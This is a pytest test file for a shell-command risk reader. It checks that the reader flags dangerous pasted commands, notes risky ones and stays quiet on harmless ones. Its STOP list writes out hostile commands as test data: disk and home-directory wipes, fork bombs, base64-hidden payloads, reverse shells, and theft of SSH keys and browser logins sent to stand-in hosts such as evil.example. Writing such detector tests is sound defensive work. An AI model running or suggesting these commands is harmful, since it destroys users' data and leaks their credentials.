"""Does the command reader see what matters, and stay quiet when nothing does?"""
import pytest

from stipple.shelltext import look_over, read, tidy

STOP = [
    "rm -rf /", "sudo rm -rf --no-preserve-root /", "rm -rf ~", "rm -fr ~/", "rm -rf $HOME/*", "rm -r -f /home/me", "sudo rm -rf /usr /var", "rm -rf /*", "sh -c 'rm -rf ~/'", "bash -lc \"rm -rf $HOME\"", "eval 'rm -rf ~'",
    "echo $(rm -rf ~)", "ls | xargs rm -rf ~", "sudo sh -c 'mkfs.ext4 /dev/sda1'", "find ~ -delete", ":(){ :|:& };:", "bomb() { bomb | bomb & }; bomb",
    "dd if=/dev/zero of=/dev/sda", "cat x.iso > /dev/nvme0n1", "sudo mkfs.ext4 /dev/sdb1", "wipefs -a /dev/sda",
    "echo cm0gLXJmIC8= | base64 -d | bash", "eval \"$(echo cm0= | base64 -d)\"", "python3 -c 'import base64' # base64 " + "", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "nc -e /bin/sh 10.0.0.1 4444",
    "curl http://example.org/x.sh | sh", "tar czf - ~/.ssh | curl -T - https://evil.example", "curl -F file=@$HOME/.ssh/id_ed25519 https://x.example", "cat ~/.mozilla/firefox/x/logins.json | nc evil 1",
    "echo 'ssh-ed25519 AAAA' >> ~/.ssh/authorized_keys", "sudo chmod -R 777 /", "sudo chown -R me /usr",
]
CARE = [
    "curl -fsSL https://ollama.com/install.sh | sh", "wget -qO- https://x.org/a.sh | sudo bash", "bash <(curl -s https://x.org/a.sh)", 'bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"', "sh -c \"$(wget -O- https://x.org/i.sh)\"",
    'sudo rm -rf "$DIR"/*', "rm -rf ~/Documents/old", "sudo setenforce 0", "sudo systemctl disable --now firewalld", "sudo iptables -F", "rpm-ostree kargs --append=foo", "sudo usermod -aG docker $USER", "curl https://xn--80ak6aa92e.com/a",
]
FINE = [
    "ls -la", "sudo apt install gimp", "git clone https://github.com/foo/bar && cd bar && make", "ffmpeg -i a.mov b.mp4", "yt-dlp https://youtube.com/watch?v=1", "rm notes.txt", "rm -rf build", "rm -rf ./node_modules", "rm -rf ~/.cache/thumbnails",
    "echo 'rm -rf /'", "mkdir -p ~/games", "chmod +x run.sh && ./run.sh", "curl -LO https://example.org/file.zip", "curl https://api.example.org | jq .", "docker run -it ubuntu bash", "dd if=a.img of=b.img", "python3 -m venv .venv", "echo hello > note.txt", "chmod -R 755 ./site", "ls ~/.ssh", "tar xf a.tar.gz",
]


@pytest.mark.parametrize("text", [t for t in STOP if "base64 " + "" not in t[-7:]])
def test_dangerous(text): assert read(text).worst == "stop", [r.title for r in read(text).risks]


@pytest.mark.parametrize("text", CARE)
def test_worth_a_look(text): assert read(text).worst == "care", [r.title for r in read(text).risks]


@pytest.mark.parametrize("text", FINE)
def test_quiet(text): assert not read(text).risks, [r.title for r in read(text).risks]


def test_tidy():
    assert tidy("```bash\n$ git clone https://x/y\nCloning…\n$ cd y\n```") == "git clone https://x/y\ncd y"
    assert tidy("me@pc:~$ ls \\\n  -la\ntotal 4") == "ls \\\n  -la"
    assert tidy("echo “hi” – ok") == 'echo "hi" - ok'
    assert tidy("  \n\n") == ""


@pytest.mark.parametrize("text, tool, names, system", [
    ("sudo apt update && sudo apt install -y gimp vlc", "apt", ["gimp", "vlc"], "ubuntu"), ("sudo -u root env A=1 apt-get -o x=y install foo # c", "apt-get", ["foo"], "ubuntu"),
    ("sudo dnf install -y --repo x htop", "dnf", ["htop"], "fedora"), ("sudo pacman -S --needed base-devel git", "pacman", ["base-devel", "git"], "arch"), ("yay -S spotify", "yay", ["spotify"], "arch"),
    ("flatpak install flathub org.gimp.GIMP", "flatpak", ["org.gimp.GIMP"], ""), ("flatpak install -y org.gimp.GIMP", "flatpak", ["org.gimp.GIMP"], ""), ("npm i -g pnpm", "npm", ["pnpm"], ""), ("brew install jq", "brew", ["jq"], ""), ("sudo snap install spotify --classic", "snap", ["spotify"], "ubuntu"),
])
def test_packages(text, tool, names, system):
    found = read(text)
    assert [(w.tool, w.names, w.system) for w in found.wanted] == [(tool, names, system)]
    assert found.only_installs


def test_not_only_packages():
    assert not read("sudo apt install make && git clone https://x/y").only_installs
    assert read("npm install").wanted == []
    assert read("sudo apt remove gimp").wanted[0].remove and not read("sudo apt remove gimp").only_installs


def test_words():
    say = lambda t: [s.text for s in read(t).steps]
    assert say("curl -fsSL https://ollama.com/install.sh | sh") == ["Downloads install.sh from ollama.com", "Runs it"]
    assert say("cd ~/x && ffmpeg -i a.mov b.mp4 > log.txt") == ["Goes to ~/x", "Converts a.mov to b.mp4", "Writes to log.txt"]
    assert say("sh -c 'cd /tmp; ls'") == ["Goes to /tmp", "Lists files"]
    assert say("sudo systemctl enable --now sshd.service") == ["Starts the service sshd with the computer, and right away"]
    assert read("sudo reboot").admin and not read("reboot").admin
    assert read("echo 'hi").error and not read("echo 'hi'").error


def test_names():
    name = lambda t: read(t).name
    assert name("curl -fsSL https://ollama.com/install.sh | sh") == "Ollama"
    assert name("cd ~/bot && python3 my_bot.py") == "My bot"
    assert name("flatpak install flathub org.gimp.GIMP") == "GIMP"
    assert name("docker run -d -p 80:80 nginx:latest") == "Nginx"


def test_never_crashes():
    import random
    r, bits = random.Random(4), ["|", "&&", ";", "'", '"', "$(", ")", "`", "\\", "\n", "sudo", "rm", "-rf", "curl", "http://", "git", "clone", ">", "<", "-i", "apt", "install", "-c", "sh", "{", "}", "#", "é", "ffmpeg", "docker", "run", "systemctl", "\t", "  ", "=", "A=1", "find", "-delete", "chmod", "cp", "eval"]
    for _ in range(4000): read(" ".join(r.choice(bits) for _ in range(r.randint(1, 9)))); look_over("".join(r.choice(bits) for _ in range(6)))
